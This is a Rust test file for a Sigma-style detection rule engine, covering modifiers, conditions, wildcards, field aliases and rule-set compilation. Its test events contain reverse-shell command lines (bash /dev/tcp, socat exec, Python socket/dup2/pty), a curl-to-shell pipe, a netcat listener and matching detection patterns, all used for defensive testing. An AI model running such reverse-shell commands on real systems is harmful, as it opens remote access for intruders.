use super::*;
use crate::event::{Actor, FileInfo, Network, Process, Script};

fn proc_event(path: &str, cmd: &str, parent: &str) -> Event {
    let mut e = Event::new(EventClass::ProcessActivity, Activity::Launch);
    e.os = "linux".into();
    e.process = Some(Process {
        pid: 10,
        name: crate::util::basename(path).to_string(),
        path: path.into(),
        cmd_line: cmd.into(),
        user: "alice".into(),
        ..Default::default()
    });
    e.actor = Some(Actor {
        process: Some(Process { path: parent.into(), ..Default::default() }),
        user: "alice".into(),
    });
    e
}

fn rule(yaml: &str) -> Rule {
    Rule::from_yaml(yaml).unwrap_or_else(|e| panic!("rule failed to compile: {e}\n{yaml}"))
}

const HEAD: &str = "title: t\nid: 00000000-0000-0000-0000-000000000001\nstatus: test\nlevel: high\ntags: [attack.execution, attack.t1059.004]\nlogsource: {category: process_creation, product: linux}\n";

fn r(detection: &str) -> Rule {
    rule(&format!("{HEAD}detection:\n{detection}"))
}

#[test]
fn metadata() {
    let x = r("  sel:\n    Image: /usr/bin/curl\n  condition: sel\n");
    assert_eq!(x.severity, 3);
    assert_eq!(x.mitre, vec!["T1059.004".to_string()]);
    assert_eq!(x.confidence(), 75);
}

#[test]
fn equals_is_case_insensitive_by_default_and_cased_modifier() {
    let ev = proc_event("/usr/bin/Curl", "curl x", "/bin/bash");
    assert!(r("  sel:\n    Image: /usr/bin/curl\n  condition: sel\n").matches(&ev));
    assert!(!r("  sel:\n    Image|cased: /usr/bin/curl\n  condition: sel\n").matches(&ev));
    assert!(r("  sel:\n    Image|cased: /usr/bin/Curl\n  condition: sel\n").matches(&ev));
}

#[test]
fn contains_startswith_endswith_and_lists() {
    let ev = proc_event("/tmp/x/payload", "payload --connect 10.0.0.1", "/bin/bash");
    assert!(r("  sel:\n    CommandLine|contains: CONNECT\n  condition: sel\n").matches(&ev));
    assert!(r("  sel:\n    Image|startswith: ['/var/tmp/', '/tmp/']\n  condition: sel\n").matches(&ev));
    assert!(r("  sel:\n    Image|endswith: '/payload'\n  condition: sel\n").matches(&ev));
    assert!(!r("  sel:\n    Image|endswith: ['/curl', '/wget']\n  condition: sel\n").matches(&ev));
    // Multiple keys in one map are AND.
    assert!(!r("  sel:\n    Image|startswith: /tmp/\n    User: bob\n  condition: sel\n").matches(&ev));
}

#[test]
fn all_modifier() {
    let ev = proc_event("/usr/bin/socat", "socat tcp:1.2.3.4:4444 exec:/bin/sh", "/bin/bash");
    assert!(r("  sel:\n    CommandLine|contains|all: ['socat', 'exec:']\n  condition: sel\n").matches(&ev));
    assert!(!r("  sel:\n    CommandLine|contains|all: ['socat', 'pty']\n  condition: sel\n").matches(&ev));
}

#[test]
fn regex_modifier_and_case() {
    let ev = proc_event("/usr/bin/curl", "curl http://x | SH", "/bin/bash");
    assert!(r("  sel:\n    CommandLine|re: '\\|\\s*(sudo\\s+)?(ba|z|da)?sh(\\s|$)'\n  condition: sel\n").matches(&ev));
    assert!(!r("  sel:\n    CommandLine|re|cased: '\\|\\s*sh$'\n  condition: sel\n").matches(&ev));
}

#[test]
fn bad_rules_are_rejected() {
    assert!(Rule::from_yaml(&format!("{HEAD}detection:\n  sel:\n    Image|bogus: x\n  condition: sel\n")).is_err());
    assert!(Rule::from_yaml(&format!("{HEAD}detection:\n  sel:\n    NoSuchField: x\n  condition: sel\n")).is_err());
    assert!(Rule::from_yaml(&format!("{HEAD}detection:\n  sel:\n    CommandLine|re: '('\n  condition: sel\n")).is_err());
    assert!(Rule::from_yaml(&format!("{HEAD}detection:\n  sel:\n    Image: x\n  condition: other\n")).is_err());
    assert!(Rule::from_yaml("title: x\nid: 1\nlogsource: {category: process_creation}\ndetection:\n  condition: a\n").is_err());
    assert!(Rule::from_yaml("{{{{").is_err());
}

#[test]
fn wildcards_in_values() {
    let ev = proc_event("/usr/bin/python3.11", "python3.11 -c 'import pty'", "/bin/bash");
    assert!(r("  sel:\n    Image: '/usr/bin/python3*'\n  condition: sel\n").matches(&ev));
    assert!(r("  sel:\n    Image: '/usr/bin/python?.11'\n  condition: sel\n").matches(&ev));
    assert!(!r("  sel:\n    Image: '/usr/bin/python3'\n  condition: sel\n").matches(&ev));
    assert!(r("  sel:\n    CommandLine|contains: 'import*pty'\n  condition: sel\n").matches(&ev));
    // Escaped star is literal.
    assert!(!r("  sel:\n    Image: '/usr/bin/python3\\*'\n  condition: sel\n").matches(&ev));
}

#[test]
fn windows_backslash_values_are_literal() {
    let mut ev = proc_event("C:\\Windows\\System32\\rundll32.exe", "rundll32.exe \\\\host\\share\\x.dll,Run", "C:\\x\\WINWORD.EXE");
    ev.os = "windows".into();
    let yaml = "title: t\nid: w\nlevel: high\nlogsource: {category: process_creation, product: windows}\ndetection:\n  img:\n    Image|endswith: '\\rundll32.exe'\n  arg:\n    CommandLine|contains: ['\\\\\\\\']\n  parent:\n    ParentImage|endswith: '\\winword.exe'\n  condition: img and arg and parent\n";
    assert!(rule(yaml).matches(&ev));
}

#[test]
fn condition_one_of_wildcard_and_not() {
    let ev = proc_event("/bin/bash", "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", "/usr/sbin/nginx");
    let det = "  sel_tcp:\n    CommandLine|contains: '/dev/tcp/'\n  sel_nc:\n    CommandLine|contains: 'nc -e'\n  filter:\n    ParentImage|endswith: '/sshd'\n  condition: 1 of sel* and not filter\n";
    assert!(r(det).matches(&ev));
    let det_all = "  sel_tcp:\n    CommandLine|contains: '/dev/tcp/'\n  sel_nc:\n    CommandLine|contains: 'nc -e'\n  condition: all of sel*\n";
    assert!(!r(det_all).matches(&ev));
    let ev2 = proc_event("/bin/bash", "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", "/usr/sbin/sshd");
    assert!(!r(det).matches(&ev2));
    let them = "  a:\n    Image|endswith: /bash\n  b:\n    CommandLine|contains: /dev/tcp/\n  condition: all of them\n";
    assert!(r(them).matches(&ev));
    let paren = "  a:\n    Image|endswith: /zsh\n  b:\n    CommandLine|contains: /dev/tcp/\n  c:\n    User: alice\n  condition: (a or b) and c\n";
    assert!(r(paren).matches(&ev));
    let prec = "  a:\n    Image|endswith: /zsh\n  b:\n    CommandLine|contains: /dev/tcp/\n  c:\n    User: bob\n  condition: a or b and c\n";
    assert!(!r(prec).matches(&ev));
    let neg = "  a:\n    Image|endswith: /zsh\n  b:\n    User: bob\n  condition: not a and not b\n";
    assert!(r(neg).matches(&ev));
}

#[test]
fn list_of_maps_and_keywords() {
    let ev = proc_event("/usr/bin/nc", "nc -lvp 4444", "/bin/bash");
    let lm = "  sel:\n    - Image|endswith: /ncat\n    - Image|endswith: /nc\n      CommandLine|contains: '-l'\n  condition: sel\n";
    assert!(r(lm).matches(&ev));
    let kw = "  kw:\n    - 'lvp'\n    - 'zzz'\n  condition: kw\n";
    assert!(r(kw).matches(&ev));
}

#[test]
fn exists_null_gt_lt_and_numbers() {
    let mut ev = Event::new(EventClass::NetworkActivity, Activity::Connect);
    ev.network = Some(Network { dst_ip: "10.1.2.3".into(), dst_port: 4444, ..Default::default() });
    ev.process = Some(Process { path: "/usr/bin/nc".into(), ..Default::default() });
    let mk = |det: &str| {
        rule(&format!("title: n\nid: n\nlevel: low\nlogsource: {{category: network_connection}}\ndetection:\n{det}"))
    };
    assert!(mk("  sel:\n    DestinationPort: 4444\n  condition: sel\n").matches(&ev));
    assert!(mk("  sel:\n    DestinationPort: [80, 4444]\n  condition: sel\n").matches(&ev));
    assert!(mk("  sel:\n    DestinationPort|gt: 1024\n  condition: sel\n").matches(&ev));
    assert!(!mk("  sel:\n    DestinationPort|lt: 1024\n  condition: sel\n").matches(&ev));
    assert!(mk("  sel:\n    DestinationIp|startswith: '10.'\n  condition: sel\n").matches(&ev));
    assert!(mk("  sel:\n    DestinationHostname|exists: false\n  condition: sel\n").matches(&ev));
    assert!(mk("  sel:\n    DestinationIp|exists: true\n  condition: sel\n").matches(&ev));
    assert!(mk("  sel:\n    DestinationHostname: null\n  condition: sel\n").matches(&ev));
    // A process_creation rule never sees network events.
    assert!(!r("  sel:\n    Image|endswith: /nc\n  condition: sel\n").matches(&ev));
}

#[test]
fn aliases_cover_contract_fields() {
    let mut ev = Event::new(EventClass::FileActivity, Activity::Create);
    ev.os = "linux".into();
    ev.file = Some(FileInfo { path: "/etc/cron.d/evil".into(), ..Default::default() });
    ev.process = Some(Process { path: "/tmp/dropper".into(), sha256: "AB".repeat(32), ..Default::default() });
    let y = format!(
        "title: f\nid: f\nlevel: high\nlogsource: {{category: file_event, product: linux}}\ndetection:\n  a:\n    TargetFilename|startswith: /etc/cron\n  b:\n    Image|startswith: /tmp/\n  c:\n    sha256: '{}'\n  condition: a and b and c\n",
        "ab".repeat(32)
    );
    assert!(rule(&y).matches(&ev));
    // Product mismatch.
    ev.os = "macos".into();
    assert!(!rule(&y).matches(&ev));
}

#[test]
fn array_fields_match_any_element() {
    let mut ev = Event::new(EventClass::BrowserActivity, Activity::ExtensionInstall);
    ev.browser = Some(crate::event::Browser { permissions: vec!["tabs".into(), "nativeMessaging".into()], ..Default::default() });
    let y = "title: b\nid: b\nlevel: medium\nlogsource: {category: browser}\ndetection:\n  install:\n    activity: extension_install\n  perms:\n    browser.permissions: ['<all_urls>', 'nativemessaging']\n  condition: install and perms\n";
    assert!(rule(y).matches(&ev));
}

#[test]
fn script_category_matches_script_following_launches() {
    let mut ev = proc_event("/usr/bin/python3", "python3 /tmp/x.py", "/bin/bash");
    let y = "title: s\nid: s\nlevel: high\nlogsource: {category: script}\ndetection:\n  sock:\n    ScriptBlockText|contains: 'socket.socket'\n  dup:\n    ScriptBlockText|contains: ['os.dup2', 'pty.spawn']\n  condition: sock and dup\nresponse: {action: kill_process, min_mode: prevent}\n";
    let rl = rule(y);
    assert!(!rl.matches(&ev), "no script context yet");
    ev.process.as_mut().unwrap().script = Some(Script {
        interpreter: "python".into(),
        path: "/tmp/x.py".into(),
        content_sha256: String::new(),
        content_excerpt: "import socket,os,pty;s=socket.socket();os.dup2(s.fileno(),0)".into(),
    });
    assert!(rl.matches(&ev));
    assert_eq!(rl.response.as_ref().unwrap().action, ResponseAction::KillProcess);
    let rs = RuleSet::new(vec![rl]);
    assert_eq!(rs.evaluate(&ev).len(), 1);
}

#[test]
fn ruleset_skips_bad_and_duplicate_rules() {
    let good = format!("{HEAD}detection:\n  sel:\n    Image: /x\n  condition: sel\n");
    let bad = format!("{HEAD}detection:\n  sel:\n    Image|nope: /x\n  condition: sel\n");
    let (rs, errs) = RuleSet::compile(vec![("a".to_string(), good.as_str()), ("b".to_string(), bad.as_str()), ("c".to_string(), good.as_str())]);
    assert_eq!(rs.len(), 1);
    assert_eq!(errs.len(), 2);
}
